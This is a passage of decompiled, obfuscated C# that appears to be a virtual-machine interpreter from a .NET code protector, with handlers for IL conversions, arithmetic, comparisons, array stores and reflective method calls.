			obj2 = global::_0005_200A._000E(obj);
			lock (global::_0005_200A.m__0006_2008)
			{
				global::_0005_200A.m__0006_2008.Remove(_0008);
			}
		}
		return obj2(_000E, _0006);
	}

	private void _0003_2001(bool _0008)
	{
		global::_0005 obj = _000E();
		int num = obj._0008() switch
		{
			1 => (!_0008) ? ((global::_000F)obj)._0008() : ((global::_000F)obj)._0008(), 
			13 => (int)((!_0008) ? ((_000E_2009)obj)._0008() : checked((int)((_000E_2009)obj)._0008())), 
			19 => (!_0008) ? ((int)Convert.ToUInt64(((_0008_0003)obj)._0008())) : checked((int)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (!_0008) ? ((int)((_0005_2009)obj)._0008()) : checked((int)((_0005_2009)obj)._0008()), 
			0 => (int)((IntPtr.Size != 4) ? ((!_0008) ? ((long)((_0005_2003)obj)._0008()) : checked((int)(long)((_0005_2003)obj)._0008())) : ((!_0008) ? ((int)((_0005_2003)obj)._0008()) : ((int)((_0005_2003)obj)._0008()))), 
			_ => throw new InvalidOperationException(), 
		};
		global::_000F obj2 = new global::_000F();
		obj2._0008(num);
		_0003(obj2);
	}

	private void _0008(_0003_2009 _0008)
	{
		global::_0003 obj = this._0008(_0008._000E());
		MethodBase methodBase = this._0008(_0008._000E(), obj);
		int num = _0008._0008();
		bool flag = (num & 0x40000000) != 0;
		num &= -1073741825;
		Type[] array = this.m__0006_2001;
		Type[] array2 = this.m__000E_2008;
		try
		{
			this.m__0006_2001 = ((methodBase is ConstructorInfo) ? null : methodBase.GetGenericArguments());
			this.m__000E_2008 = methodBase.DeclaringType.GetGenericArguments();
			this._0008(num, this.m__0006_2001, this.m__000E_2008, flag);
		}
		finally
		{
			this.m__0006_2001 = array;
			this.m__000E_2008 = array2;
		}
	}

	private static void _0008_200B(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(global::_0003_2002._0008);
	}

	private static void _0005_2005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(_0008._0006(obj2, obj));
	}

	private static void _0005_200B_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(2);
	}

	private static void _000F_2004(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(new _000E_2009(obj._0008() switch
		{
			1 => (uint)((global::_000F)obj)._0008(), 
			13 => ((_000E_2009)obj)._0008(), 
			19 => (long)Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => (long)checked((ulong)((_0005_2009)obj)._0008()), 
			0 => (IntPtr.Size != 4) ? ((long)((_0005_2003)obj)._0008()) : ((uint)(int)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		}));
	}

	private void _0008(global::_0003_2001 _0008, global::_0005 _000E)
	{
		switch (((global::_0005)_0008)._0008())
		{
		case 2:
			((_000F_2000)_0008)._0008()._0005_2008_2006_2000_0008(_000E);
			break;
		case 23:
			this.m__0002_200A[((_0002_2001)_0008)._0008()]._0005_2008_2006_2000_0008(_000E);
			break;
		case 18:
		{
			_0006_2000 obj3 = (_0006_2000)_0008;
			FieldInfo fieldInfo = obj3._0008();
			global::_0005 obj4 = global::_0005._0008(_000E._0005_2008_2006_2000_0008(), fieldInfo.FieldType);
			fieldInfo.SetValue(obj3._0008(), obj4._0005_2008_2006_2000_0008());
			global::_0003_2001 obj5 = obj3._0008();
			if (obj5 != null && fieldInfo.DeclaringType.IsValueType)
			{
				this._0008(obj5, global::_0005._0008(obj3._0008(), null));
			}
			break;
		}
		case 11:
		case 24:
		{
			_0003_2007 obj = (_0003_2007)_0008;
			global::_0005 obj2 = global::_0005._0008(_000E._0005_2008_2006_2000_0008(), obj._0008());
			obj._0003_2007_2008_2006_2000_0008(obj2._0005_2008_2006_2000_0008());
			break;
		}
		default:
			throw new ArgumentOutOfRangeException();
		}
	}

	private void _0008(uint _0008)
	{
		this.m__0008_2008 = _0008;
	}

	private static void _0005_2004_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(_000E);
	}

	private static void _0008_2008_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(_0008: true, _000E: false);
	}

	private global::_0005 _0003(global::_0005 _0008, global::_0005 _000E)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				int num = ((global::_000F)_0008)._0008();
				int num2 = ((global::_000F)_000E)._0008();
				global::_000F obj = new global::_000F();
				obj._0008(num & num2);
				return obj;
			}
			if (_000E._0008() == 19)
			{
				int num3 = ((global::_000F)_0008)._0008();
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					long num4 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
					return new _000E_2009(num3 & num4);
				}
				int num5 = Convert.ToInt32(_000E._0005_2008_2006_2000_0008());
				global::_000F obj2 = new global::_000F();
				obj2._0008(num3 & num5);
				return obj2;
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				long num6 = ((_000E_2009)_0008)._0008();
				long num7 = ((_000E_2009)_000E)._0008();
				_000E_2009 obj3 = new _000E_2009();
				obj3._0008(num6 & num7);
				return obj3;
			}
			if (_000E._0008() == 19)
			{
				int num8 = ((global::_000F)_0008)._0008();
				long num9 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
				return new _000E_2009(num8 & num9);
			}
		}
		if (_0008._0008() == 19)
		{
			if (_000E._0008() == 1)
			{
				int num10 = ((global::_000F)_000E)._0008();
				Type underlyingType2 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008()) & num10);
				}
				int num11 = Convert.ToInt32(_0008._0005_2008_2006_2000_0008());
				global::_000F obj4 = new global::_000F();
				obj4._0008(num11 & num10);
				return obj4;
			}
			if (_000E._0008() == 13)
			{
				long num12 = Convert.ToInt64(_0008._0005_2008_2006_2000_0008());
				long num13 = ((_000E_2009)_000E)._0008();
				_000E_2009 obj5 = new _000E_2009();
				obj5._0008(num12 & num13);
				return obj5;
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
				Type underlyingType4 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong) || underlyingType4 == typeof(long) || underlyingType4 == typeof(ulong))
				{
					long num14 = Convert.ToInt64(_0008._0005_2008_2006_2000_0008());
					long num15 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
					return new _000E_2009(num14 & num15);
				}
				int num16 = Convert.ToInt32(_0008._0005_2008_2006_2000_0008());
				int num17 = Convert.ToInt32(_000E._0005_2008_2006_2000_0008());
				return new global::_000F(num16 & num17);
			}
		}
		throw new InvalidOperationException();
	}

	private static void _000F_2006(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(_0008: false, _000E: false);
	}

	private static void _0002_2001_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002_2001(_0008: false);
	}

	private string _0008(int _0008)
	{
		lock (global::_0005_200A.m__000E_200A)
		{
			bool flag = true;
			if (flag && global::_0005_200A.m__000E_200A.TryGetValue(_0008, out var value))
			{
				return (string)value;
			}
			global::_0003 obj = this._0008(_0008);
			if (obj._0008() == 0)
			{
				return this.m__0003_2008.ResolveString(obj._0008());
			}
			string text = ((_0005_2002)obj._0008())._0008();
			if (flag)
			{
				global::_0005_200A.m__000E_200A.Add(_0008, text);
			}
			return text;
		}
	}

	private static void _0003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003();
	}

	private static void _0008_2006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(0);
	}

	private static void _000E_2000_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E_2001(_0008: true);
	}

	private Stack<_0003_2001> _0008()
	{
		Stack<_0003_2001> stack = this.m__000F_200A;
		if (stack == null)
		{
			stack = (this.m__000F_200A = new Stack<_0003_2001>());
			stack.Push(new _0003_2001
			{
				_000E = this.m__000E_2001,
				_0006 = this.m__000E_2001._0008(),
				_0003 = this.m__0008_2006
			});
		}
		return stack;
	}

	private static void _000F_200A_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(2);
	}

	private static void _0002_2008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(global::_0003_2002._0008);
	}

	private static void _0008_2004_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(byte));
	}

	private static string _0008(MethodBase _0008)
	{
		Type declaringType = _0008.DeclaringType;
		ParameterInfo[] parameters = _0008.GetParameters();
		string[] array = new string[parameters.Length];
		for (int i = 0; i < parameters.Length; i++)
		{
			ParameterInfo parameterInfo = parameters[i];
			array[i] = string.Format(_0006_001A._0008(588429121), parameterInfo.ParameterType, parameterInfo.Name);
		}
		string text = string.Join(_0006_001A._0008(588429139), array);
		return declaringType.FullName + _0006_001A._0008(588427509) + _0008.Name + _0006_001A._0008(588429146) + text + _0006_001A._0008(588429154);
	}

	private static global::_0005 _0008(global::_0005 _0008, global::_0005 _000E, bool _0006)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				if (!_0006)
				{
					int num = ((global::_000F)_0008)._0008();
					int num2 = ((global::_000F)_000E)._0008();
					return new global::_000F(num % num2);
				}
				int num3 = ((global::_000F)_0008)._0008();
				uint num4 = (uint)((global::_000F)_000E)._0008();
				return new global::_000F((int)((uint)num3 % num4));
			}
			if (_000E._0008() == 13)
			{
				return _0003(new _000E_2009(((global::_000F)_0008)._0008()), _000E, _0006);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					return _0003(new _000E_2009(((global::_000F)_0008)._0008()), new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006);
				}
				return global::_0005_200A._0008(_0008, (global::_0005)new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				return _0003(_0008, _000E, _0006);
			}
			if (_000E._0008() == 1)
			{
				return _0003(_0008, new _000E_2009(((global::_000F)_000E)._0008()), _0006);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType2 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return _0003(_0008, new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006);
				}
				return _0003(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006);
			}
		}
		if (_0008._0008() == 8 && _000E._0008() == 8)
		{
			_0005_2009 obj = new _0005_2009();
			obj._0008(((_0005_2009)_0008)._0008() % ((_0005_2009)_000E)._0008());
			return obj;
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong))
			{
				return global::_0005_200A._0008((global::_0005)new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())), _000E, _0006);
			}
			return global::_0005_200A._0008((global::_0005)new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())), _000E, _0006);
		}
		throw new InvalidOperationException();
	}

	private static global::_0005 _0003(global::_0005 _0008, global::_0005 _000E, bool _0006)
	{
		if (!_0006)
		{
			long num = ((_000E_2009)_0008)._0008();
			long num2 = ((_000E_2009)_000E)._0008();
			return new _000E_2009(num % num2);
		}
		long num3 = ((_000E_2009)_0008)._0008();
		ulong num4 = (ulong)((_000E_2009)_000E)._0008();
		return new _000E_2009((long)((ulong)num3 % num4));
	}

	private static object _0008(MethodBase _0008, object _000E, object[] _0006)
	{
		if (_0008.IsConstructor)
		{
			try
			{
				return Activator.CreateInstance(_0008.DeclaringType, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic, null, _0006, null);
			}
			catch (AmbiguousMatchException)
			{
				return ((ConstructorInfo)_0008).Invoke(BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic, null, _0006, null);
			}
		}
		return _0008.Invoke(_000E, _0006);
	}

	private static void _000F_2006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(new global::_000F(checked(obj._0008() switch
		{
			1 => (sbyte)(uint)((global::_000F)obj)._0008(), 
			13 => (sbyte)(ulong)((_000E_2009)obj)._0008(), 
			19 => (sbyte)Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => (sbyte)((_0005_2009)obj)._0008(), 
			0 => (IntPtr.Size != 4) ? ((sbyte)(ulong)(long)((_0005_2003)obj)._0008()) : ((sbyte)(uint)(int)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		})));
	}

	private static void _0002_2007(_0005_200A _0008, global::_0005 _000E)
	{
		object obj = _0008._000E()._0005_2008_2006_2000_0008();
		long num = _0008._0008();
		Array array = (Array)_0008._000E()._0005_2008_2006_2000_0008();
		Type elementType = array.GetType().GetElementType();
		if (elementType == typeof(short))
		{
			global::_0005 obj2 = global::_0005._0008(obj, typeof(short));
			((short[])array)[num] = (short)obj2._0005_2008_2006_2000_0008();
		}
		else if (elementType == typeof(ushort))
		{
			global::_0005 obj3 = global::_0005._0008(obj, typeof(ushort));
			((ushort[])array)[num] = (ushort)obj3._0005_2008_2006_2000_0008();
		}
		else if (elementType == typeof(char))
		{
			global::_0005 obj4 = global::_0005._0008(obj, typeof(char));
			((char[])array)[num] = (char)obj4._0005_2008_2006_2000_0008();
		}
		else if (elementType.IsEnum)
		{
			_0008._0008(elementType, obj, num, array);
		}
		else
		{
			_0008._0008(typeof(short), obj, num, array);
		}
	}

	private bool _0008(MethodBase _0008)
	{
		if (!_0008.IsVirtual)
		{
			return false;
		}
		if (this._0008(this.m__0008_200A._0008(), _000E: true).IsSubclassOf(_0008.DeclaringType))
		{
			return true;
		}
		return false;
	}

	private static _0006 _0008(_0008 _0008)
	{
		lock (global::_0005_200A.m__0006_2004)
		{
			global::_0005_200A.m__0006_2004.TryGetValue(_0008, out var value);
			return value;
		}
	}

	private void _000E(bool _0008, bool _000E)
	{
		global::_0005 obj = this._000E();
		global::_0005 obj2 = this._000E();
		_0003(global::_0005_200A._0008(obj2, obj, _0008, _000E));
	}

	private static void _000F_200A_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_000F obj = (global::_000F)_000E;
		MethodBase methodBase = _0008._0008(obj._0008());
		global::_0005[] array = _0008.m__0005_200A;
		foreach (global::_0005 obj2 in array)
		{
			_0008._0003(obj2);
		}
		_0008._0008(methodBase, _000E: false);
	}

	private static void _0008(ILGenerator _0008, int _000E)
	{
		switch (_000E)
		{
		case -1:
			_0008.Emit(OpCodes.Ldc_I4_M1);
			return;
		case 0:
			_0008.Emit(OpCodes.Ldc_I4_0);
			return;
		case 1:
			_0008.Emit(OpCodes.Ldc_I4_1);
			return;
		case 2:
			_0008.Emit(OpCodes.Ldc_I4_2);
			return;
		case 3:
			_0008.Emit(OpCodes.Ldc_I4_3);
			return;
		case 4:
			_0008.Emit(OpCodes.Ldc_I4_4);
			return;
		case 5:
			_0008.Emit(OpCodes.Ldc_I4_5);
			return;
		case 6:
			_0008.Emit(OpCodes.Ldc_I4_6);
			return;
		case 7:
			_0008.Emit(OpCodes.Ldc_I4_7);
			return;
		case 8:
			_0008.Emit(OpCodes.Ldc_I4_8);
			return;
		}
		if (_000E > -129 && _000E < 128)
		{
			_0008.Emit(OpCodes.Ldc_I4_S, (sbyte)_000E);
		}
		else
		{
			_0008.Emit(OpCodes.Ldc_I4, _000E);
		}
	}

	private static void _0005_200B(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		global::_0003_2001 obj = (global::_0003_2001)_0008._000E();
		if (type.IsValueType)
		{
			object obj2 = _0008._0008(obj)._0005_2008_2006_2000_0008();
			if (global::_0003_2002._0008(type))
			{
				_0008_200A obj3 = new _0008_200A();
				((global::_0005)obj3)._0008(type);
				_0008._0008(obj, obj3);
				return;
			}
			FieldInfo[] fields = type.GetFields(BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.FlattenHierarchy);
			foreach (FieldInfo fieldInfo in fields)
			{
				fieldInfo.SetValue(obj2, global::_0005_200A._0008(fieldInfo.FieldType));
			}
		}
		else
		{
			_0008._0008(obj, new _0008_200A());
		}
	}

	public void _0008(Stream _0008, string _000E, object[] _0006)
	{
		this._0008(_0008, _000E, _0006);
	}

	private static void _0003_2002_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(sbyte));
	}

	private static bool _0008(global::_0005 _0008, global::_0005 _000E)
	{
		bool result = false;
		switch (_0008._0008())
		{
		case 1:
			if (_000E._0008() == 19)
			{
				return global::_0005_200A._0008(_0008, (global::_0005)new global::_000F(Convert.ToInt32(((_0008_0003)_000E)._0008())));
			}
			result = ((global::_000F)_0008)._0008() < ((global::_000F)_000E)._0008();
			break;
		case 13:
			if (_000E._0008() == 19)
			{
				return global::_0005_200A._0008(_0008, (global::_0005)new _000E_2009(Convert.ToInt64(((_0008_0003)_000E)._0008())));
			}
			if (_000E._0008() == 1)
			{
				return global::_0005_200A._0008(_0008, (global::_0005)new _000E_2009(((global::_000F)_000E)._0008()));
			}
			result = ((_000E_2009)_0008)._0008() < ((_000E_2009)_000E)._0008();
			break;
		case 19:
			return global::_0005_200A._0008((global::_0005)new _000E_2009(Convert.ToInt64(((_0008_0003)_0008)._0008())), _000E);
		case 8:
			result = ((_0005_2009)_0008)._0008() < ((_0005_2009)_000E)._0008();
			break;
		}
		return result;
	}

	private static void _0006(ILGenerator _0008, Type _000E)
	{
		if (!(_000E == global::_0003_2002._0008))
		{
			_0008.Emit(OpCodes.Castclass, _000E);
		}
	}

	private static bool _0006(global::_0005 _0008, global::_0005 _000E)
	{
		bool flag = false;
		switch (_0008._0008())
		{
		case 1:
			return (uint)((global::_000F)_0008)._0008() > (uint)((global::_000F)_000E)._0008();
		case 13:
			return (ulong)((_000E_2009)_0008)._0008() > (ulong)((_000E_2009)_000E)._0008();
		case 8:
		{
			double num3 = ((_0005_2009)_0008)._0008();
			double num4 = ((_0005_2009)_000E)._0008();
			return num3 > num4 || double.IsNaN(num3) || double.IsNaN(num4);
		}
		case 0:
			if (_000E._0008() == 7 && _000E._0005_2008_2006_2000_0008() == null)
			{
				return ((_0005_2003)_0008)._0008() != IntPtr.Zero;
			}
			return ((_0005_2003)_0008)._0008() != ((_0005_2003)_000E)._0008();
		case 20:
			if (_000E._0008() == 7 && _000E._0005_2008_2006_2000_0008() == null)
			{
				return ((_0003_2006)_0008)._0008() != UIntPtr.Zero;
			}
			return ((_0003_2006)_0008)._0008() != ((_0003_2006)_000E)._0008();
		case 7:
			return ((_0008_200A)_0008)._0008() != ((_0008_200A)_000E)._0008();
		case 25:
			if (_000E._0008() == 7 && _000E._0005_2008_2006_2000_0008() == null)
			{
				return true;
			}
			return ((_0006_2005)_0008)._0008() != ((_0006_2005)_000E)._0008();
		case 19:
		{
			long num = Convert.ToInt64(((_0008_0003)_0008)._0008());
			long num2 = ((_000E._0008() != 1) ? Convert.ToInt64(((_0008_0003)_000E)._0008()) : ((global::_000F)_000E)._0008());
			return num > num2;
		}
		default:
			return _0008._0005_2008_2006_2000_0008() != _000E._0005_2008_2006_2000_0008();
		}
	}

	private static void _000F_2009_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(((_0002_2001_2000)_000E)._0008());
	}

	private void _0003(bool _0008)
	{
		global::_0005 obj = _000E();
		bool flag = IntPtr.Size == 4;
		checked
		{
			IntPtr intPtr;
			switch (obj._0008())
			{
			case 1:
			{
				int num = ((global::_000F)obj)._0008();
				intPtr = ((!flag) ? ((!_0008) ? new IntPtr(unchecked((uint)num)) : new IntPtr((uint)num)) : ((!_0008) ? new IntPtr(num) : new IntPtr((int)(uint)num)));
				break;
			}
			case 13:
			{
				long num2 = ((_000E_2009)obj)._0008();
				intPtr = ((!flag) ? ((!_0008) ? new IntPtr(num2) : new IntPtr((long)(ulong)num2)) : ((!_0008) ? new IntPtr(unchecked((int)num2)) : new IntPtr((int)(ulong)num2)));
				break;
			}
			case 8:
			{
				double num3 = ((_0005_2009)obj)._0008();
				intPtr = ((!flag) ? ((!_0008) ? new IntPtr(unchecked((long)num3)) : new IntPtr((long)(ulong)num3)) : ((!_0008) ? new IntPtr(unchecked((int)(ulong)num3)) : new IntPtr((int)(ulong)num3)));
				break;
			}
			case 19:
				intPtr = ((!_0008) ? new IntPtr(Convert.ToInt64(((_0008_0003)obj)._0008())) : new IntPtr(Convert.ToInt64(((_0008_0003)obj)._0008())));
				break;
			default:
				throw new InvalidOperationException();
			}
			_0005_2003 obj2 = new _0005_2003();
			obj2._0008(intPtr);
			_0003(obj2);
		}
	}

	private static void _0005_2001_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private static void _000E_2002(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(((_0008_2006)_000E)._0008());
	}

	private static void _000F_2000_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(new global::_000F(obj._0008() switch
		{
			1 => ((global::_000F)obj)._0008(), 
			13 => (int)checked((uint)(ulong)((_000E_2009)obj)._0008()), 
			19 => (int)checked((uint)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (int)checked((uint)((_0005_2009)obj)._0008()), 
			0 => (IntPtr.Size != 4) ? ((int)checked((uint)(ulong)(long)((_0005_2003)obj)._0008())) : ((int)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		}));
	}

	private void _0008_2001()
	{
		_0008(this.m__0006_200A, global::_0005_200A._0006_2001._0008._0008);
	}

	private static void _0003_200A_2007(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		_0008.m__0006 = _0008._0008(num, _000E: true);
	}

	private void _000E(bool _0008)
	{
		global::_0005 obj = _000E();
		_0003(new global::_000F(obj._0008() switch
		{
			1 => (!_0008) ? ((byte)((global::_000F)obj)._0008()) : checked((byte)(uint)((global::_000F)obj)._0008()), 
			13 => (!_0008) ? ((byte)((_000E_2009)obj)._0008()) : checked((byte)(ulong)((_000E_2009)obj)._0008()), 
			19 => (!_0008) ? ((byte)Convert.ToUInt64(((_0008_0003)obj)._0008())) : checked((byte)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (!_0008) ? ((byte)((_0005_2009)obj)._0008()) : checked((byte)((_0005_2009)obj)._0008()), 
			0 => (IntPtr.Size != 4) ? ((!_0008) ? ((byte)(long)((_0005_2003)obj)._0008()) : checked((byte)(ulong)(long)((_0005_2003)obj)._0008())) : ((!_0008) ? ((byte)(int)((_0005_2003)obj)._0008()) : checked((byte)(int)((_0005_2003)obj)._0008())), 
			20 => (UIntPtr.Size != 4) ? ((!_0008) ? ((byte)(ulong)((_0003_2006)obj)._0008()) : checked((byte)(ulong)((_0003_2006)obj)._0008())) : ((!_0008) ? ((byte)(uint)((_0003_2006)obj)._0008()) : checked((byte)(uint)((_0003_2006)obj)._0008())), 
			_ => throw new InvalidOperationException(), 
		}));
	}

	private void _0008(bool _0008)
	{
		global::_0005 obj = _000E();
		global::_0005 obj2 = _000E();
		_0003(_0006(obj2, obj, _0008));
	}

	private static void _0002_2003(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		global::_000F obj3 = new global::_000F();
		obj3._0008(_0002(obj2, obj) ? 1 : 0);
		_0008._0003(obj3);
	}

	private static void _000F_2001(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		double num = obj._0008() switch
		{
			1 => ((global::_000F)obj)._0008(), 
			13 => ((_000E_2009)obj)._0008(), 
			19 => Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => ((_0005_2009)obj)._0008(), 
			_ => throw new InvalidOperationException(), 
		};
		_0005_2009 obj2 = new _0005_2009();
		obj2._0008(num);
		_0008._0003(obj2);
	}

	private static void _000F_2004_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(_0008._0003(obj2, obj));
	}

	private _0003_2000[] _0008(_0003_2001_2000 _0008)
	{
		_0003_2000[] array = new _0003_2000[_0008._0008()];
		for (int i = 0; i < array.Length; i++)
		{
			array[i] = this._0008(_0008);
		}
		return array;
	}

	private static _0006 _000E(_0008 _0008)
	{
		_0006 value;
		lock (global::_0005_200A.m__0006_2004)
		{
			global::_0005_200A.m__0006_2004.TryGetValue(_0008, out value);
		}
		if (value != null)
		{
			return value;
		}
		MethodBase methodBase = _0008._0008();
		lock (global::_0005_200A.m__0005)
		{
			while (global::_0005_200A.m__0005.ContainsKey(methodBase))
			{
				Monitor.Wait(global::_0005_200A.m__0005);
			}
			global::_0005_200A.m__0005[methodBase] = null;
		}
		try
		{
			lock (global::_0005_200A.m__0006_2004)
			{
				global::_0005_200A.m__0006_2004.TryGetValue(_0008, out value);
			}
			if (value == null)
			{
				value = global::_0005_200A._0008(methodBase, _0008._0008());
				lock (global::_0005_200A.m__0006_2004)
				{
					global::_0005_200A.m__0006_2004[_0008] = value;
				}
			}
			return value;
		}
		finally
		{
			lock (global::_0005_200A.m__0005)
			{
				global::_0005_200A.m__0005.Remove(methodBase);
				Monitor.PulseAll(global::_0005_200A.m__0005);
			}
		}
	}

	private static void _0006_2006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(0);
	}

	private static void _0003_2005(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(_0008: true, _000E: true);
	}

	private object _0008(int _0008)
	{
		switch (global::_000F_200A._0008(_0008))
		{
		case 16777216:
		case 33554432:
		case 452984832:
			return this.m__0003_2008.ModuleHandle.ResolveTypeHandle(_0008);
		case 67108864:
			return this.m__0003_2008.ModuleHandle.ResolveFieldHandle(_0008);
		case 100663296:
		case 721420288:
			return this.m__0003_2008.ModuleHandle.ResolveMethodHandle(_0008);
		case 167772160:
			try
			{
				return this.m__0003_2008.ModuleHandle.ResolveFieldHandle(_0008);
			}
			catch
			{
				try
				{
					return this.m__0003_2008.ModuleHandle.ResolveMethodHandle(_0008);
				}
				catch
				{
					throw new InvalidOperationException();
				}
			}
		default:
			throw new InvalidOperationException();
		}
	}

	private static void _0003_2006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		object obj = _0008._000E()._0005_2008_2006_2000_0008();
		long num = _0008._0008();
		Array array = (Array)_0008._000E()._0005_2008_2006_2000_0008();
		Type elementType = array.GetType().GetElementType();
		if (elementType == typeof(long))
		{
			global::_0005 obj2 = global::_0005._0008(obj, typeof(long));
			((long[])array)[num] = (long)obj2._0005_2008_2006_2000_0008();
		}
		else if (elementType == typeof(ulong))
		{
			global::_0005 obj3 = global::_0005._0008(obj, typeof(ulong));
			((ulong[])array)[num] = (ulong)obj3._0005_2008_2006_2000_0008();
		}
		else if (elementType.IsEnum)
		{
			_0008._0008(elementType, obj, num, array);
		}
		else
		{
			_0008._0008(typeof(long), obj, num, array);
		}
	}

	private static void _000E_2002_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(3);
	}

	private static void _0006_2001_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(ushort));
	}

	private _0003_2000 _0008(_0003_2001_2000 _0008)
	{
		_0003_2000 obj = new _0003_2000();
		obj._0008(_0008._0002());
		obj._0008(_0008._0008());
		return obj;
	}

	private long _000E()
	{
		return this.m__000E_2001._0008()._0008_2001_2008_2006_2000_000E() + this.m__0008_2006;
	}

	private static void _0003_2004_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(_0008: true);
	}

	private static void _0006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		float num = obj._0008() switch
		{
			1 => ((global::_000F)obj)._0008(), 
			13 => ((_000E_2009)obj)._0008(), 
			19 => Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => (float)((_0005_2009)obj)._0008(), 
			_ => throw new InvalidOperationException(), 
		};
		_0005_2009 obj2 = new _0005_2009();
		obj2._0008(num);
		_0008._0003(obj2);
	}

	private static void _0003_2001_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(short));
	}

	private static void _000E_2005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(_0008: false, _000E: false);
	}

	private FieldInfo _0008(int _0008, global::_0003 _000E, ref bool _0006)
	{
		if (_000E._0008() == 0)
		{
			_0006 = false;
			return this.m__0003_2008.ResolveField(_000E._0008());
		}
		_000E_2004 obj = (_000E_2004)_000E._0008();
		Type type = this._0008(obj._0008()._0008(), _000E: false);
		if (type.IsGenericType)
		{
			_0006 = false;
		}
		return type.GetField(bindingAttr: global::_0005_200A._0008(obj._0008()), name: obj._0008());
	}

	private static void _000F_2004_2007(_0005_200A _0008, global::_0005 _000E)
	{
